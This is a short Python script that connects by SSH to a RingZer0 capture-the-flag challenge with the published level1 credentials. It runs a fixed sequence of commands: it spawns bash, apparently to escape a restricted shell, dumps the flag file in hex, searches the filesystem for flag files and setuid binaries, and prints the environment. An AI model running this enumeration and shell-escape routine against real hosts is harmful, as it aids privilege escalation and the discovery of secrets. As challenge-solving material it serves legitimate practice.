#!/usr/bin/env python3
import os
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10218
USER = "level1"
PASSWORD = "level1"


def read_some(chan, timeout=0.8):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, line, delay=0.8):
    chan.send(line + "\n")
    return read_some(chan, delay)


def main():
    nonce = os.environ.get("NONCE", "manual")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=220, height=80)
    transcript = [read_some(chan, 1.5)]
    for line in [
        "bash",
        "{ echo PROBE_NONCE=%s; id; pwd; echo SHELL=$SHELL; whoami; } >&2" % nonce,
        "{ ls -la /home/level1; stat /home/level1/flag.txt; wc -c /home/level1/flag.txt; } >&2",
        "od -An -tx1 -c /home/level1/flag.txt >&2",
        "find / -maxdepth 3 \\( -iname '*flag*' -o -perm -4000 \\) -ls 2>/dev/null | head -80 >&2",
        "env | sort >&2",
        "exit",
    ]:
        transcript.append("\n$ %s\n%s" % (line, send(chan, line, 1.2)))
    chan.close()
    client.close()
    print("".join(transcript))


if __name__ == "__main__":
    main()
